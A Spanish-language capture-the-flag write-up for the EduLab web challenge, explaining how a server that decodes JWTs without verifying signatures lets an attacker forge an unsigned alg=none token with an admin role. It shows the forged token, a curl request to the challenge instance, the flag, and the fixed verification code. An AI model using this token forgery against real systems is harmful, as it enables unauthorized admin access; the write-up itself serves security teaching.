# EduLab — Ascenso a administrador

- **Categoría:** Web (Fácil) — 100 pts, 32 solves
- **Autor:** emanuelle
- **Instancia:** http://chals.tropicalhunters.com:9015
- **Flag:** `TH{jwt_s1n_f1rma_alumno_es_admin}`

## Enunciado (verbatim)

> Dentro del campus EduLab, la sesión del estudiante ana se guarda en una cookie
> con formato JWT (edulab_token). El panel de administración en /admin solo lo ven
> las administradoras.
>
> La sesión dice tu rol en el campo user_level. Revisa cómo valida el servidor ese
> token... y consigue entrar al panel de administración.

## Vulnerabilidad

**JWT `alg=none` — evasión de la verificación de firma.**

El servidor decodifica el token y confía en el claim `user_level` del payload,
pero no verifica la firma contra un secreto del lado del servidor. Como el
header `alg` se toma del propio token, un atacante puede:

1. Poner `"alg": "none"` en el header.
2. Emitir el token **sin segmento de firma** (o con uno vacío).
3. Reescribir `user_level` a `administrador`.

El verificador acepta el token sin firma, entonces el claim de rol lo controla
el atacante.

## Explotación

### 1. Observar el token legítimo

Al iniciar sesión como `ana` se obtiene un token HS256 bien formado:

```
header:   {"alg":"HS256","typ":"JWT"}
payload:  {"sub":"1001","username":"ana","user_level":"estudiante"}
```

`GET /admin` con él devuelve HTTP 200 pero el body renderiza:

```
🔒 Panel de administración
403 — Acceso restringido. Esta sección es solo para administradores.
```

O sea que la puerta de rol lee `user_level` desde el token.

### 2. Forjar un token sin firma

```
header:   {"alg":"none","typ":"JWT"}
payload:  {"sub":"1001","username":"ana","user_level":"administrador"}
signature: (vacío)
```

Tanto `"<header>.<payload>."` como `"<header>.<payload>"` son aceptados.

### 3. Leer el panel de administración

```sh
curl -s -H "Cookie: edulab_token=<forged>" http://chals.tropicalhunters.com:9015/admin
```

El 403 desaparece, la página renderiza la tabla de gestión de usuarios y la
flag se imprime encima:

```json
{"flag":"TH{jwt_s1n_f1rma_alumno_es_admin}"}
```

Mostrada como `TH{jwt_s1n_f1rma_alumno_es_admin}`.

## Causa raíz

El verificador respeta el header `alg` que manda el atacante en lugar de
imponer el algoritmo que espera:

```js
// roto — "none" desactiva la verificación por completo
const payload = jwt.decode(token);            // decodifica, nunca verifica
if (payload.user_level === "administrador") allow();
```

Corregido:

```js
// corregido — el algoritmo es constante del servidor, nunca input del cliente
const payload = jwt.verify(token, SECRET, { algorithms: ["HS256"] });
if (payload.user_level === "administrador") allow();
```

Aprendizajes clave:

1. **Nunca confiar en el header `alg`.** El algoritmo debe estar fijado por el
   servidor. `alg=none` es la falla canónica de JWT — el token se verifica a sí
   mismo.
2. **Decodificar no es verificar.** `jwt.decode()` solo hace base64; no prueba
   nada sobre la integridad. Usa `verify()`.
3. **Los claims son tan confiables como la firma que los cubre.** `user_level`
   es datos de autorización — si un atacante puede reescribirlo, elige su rol.
4. **Ni siquiera una firma correcta basta** si el secreto es débil, pero ese es
   otro tema; aquí la verificación se saltó por completo.

## Reproducción

```sh
python3 edulab-02-ascenso-a-administrador/solve.py
```

El script forja un token `alg=none` con `user_level: administrador`, solicita
`/admin` e imprime la flag.

> Instancia compartida, se reinicia cada 30 minutos. La vulnerabilidad está en el
> verificador, así que el exploit no se ve afectado por el reinicio.
